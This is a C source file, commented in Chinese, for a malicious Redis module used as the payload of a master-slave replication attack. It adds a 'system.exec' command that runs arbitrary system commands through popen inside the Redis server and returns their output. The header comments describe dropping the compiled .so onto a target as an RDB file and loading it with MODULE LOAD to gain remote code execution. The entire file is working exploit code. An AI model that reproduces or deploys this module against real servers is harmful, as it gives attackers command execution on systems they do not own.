/*
 * exp.c — 恶意 Redis 模块 (主从复制攻击 payload)
 *
 * 注册命令 system.exec <cmd>，在 Redis 进程内通过 popen 执行系统命令并返回输出。
 * 该 .so 被当作 RDB 落盘到目标 Redis 后，通过 MODULE LOAD 加载即可 RCE。
 *
 * 编译: 见 Makefile (需要 redismodule.h，对应 Redis 5.0.x API)
 */
#include "redismodule.h"
#include <stdlib.h>
#include <string.h>
#include <stdio.h>

/* system.exec <cmd> */
int SystemExec_RedisCommand(RedisModuleCtx *ctx, RedisModuleString **argv, int argc) {
    if (argc < 2) {
        return RedisModule_WrongArity(ctx);
    }
    size_t cmd_len;
    const char *cmd = RedisModule_StringPtrLen(argv[1], &cmd_len);
    char *cmd_str = (char *)malloc(cmd_len + 1);
    if (!cmd_str) {
        return RedisModule_ReplyWithError(ctx, "OOM");
    }
    memcpy(cmd_str, cmd, cmd_len);
    cmd_str[cmd_len] = '\0';

    FILE *fp = popen(cmd_str, "r");
    free(cmd_str);
    if (!fp) {
        return RedisModule_ReplyWithError(ctx, "popen failed");
    }

    char buf[4096];
    char *out = NULL;
    size_t total = 0, cap = 0;
    while (fgets(buf, sizeof(buf), fp) != NULL) {
        size_t n = strlen(buf);
        if (total + n + 1 > cap) {
            cap = (total + n + 1) * 2;
            char *tmp = (char *)realloc(out, cap);
            if (!tmp) { free(out); pclose(fp); return RedisModule_ReplyWithError(ctx, "OOM"); }
            out = tmp;
        }
        memcpy(out + total, buf, n);
        total += n;
    }
    pclose(fp);

    if (out) {
        RedisModule_ReplyWithStringBuffer(ctx, out, total);
        free(out);
    } else {
        RedisModule_ReplyWithStringBuffer(ctx, "", 0);
    }
    return REDISMODULE_OK;
}

int RedisModule_OnLoad(RedisModuleCtx *ctx, RedisModuleString **argv, int argc) {
    REDISMODULE_NOT_USED(argv);
    REDISMODULE_NOT_USED(argc);
    if (RedisModule_Init(ctx, "exp", 1, REDISMODULE_APIVER_1) == REDISMODULE_ERR)
        return REDISMODULE_ERR;
    if (RedisModule_CreateCommand(ctx, "system.exec", SystemExec_RedisCommand,
                                  "", 0, 0, 0) == REDISMODULE_ERR)
        return REDISMODULE_ERR;
    return REDISMODULE_OK;
}
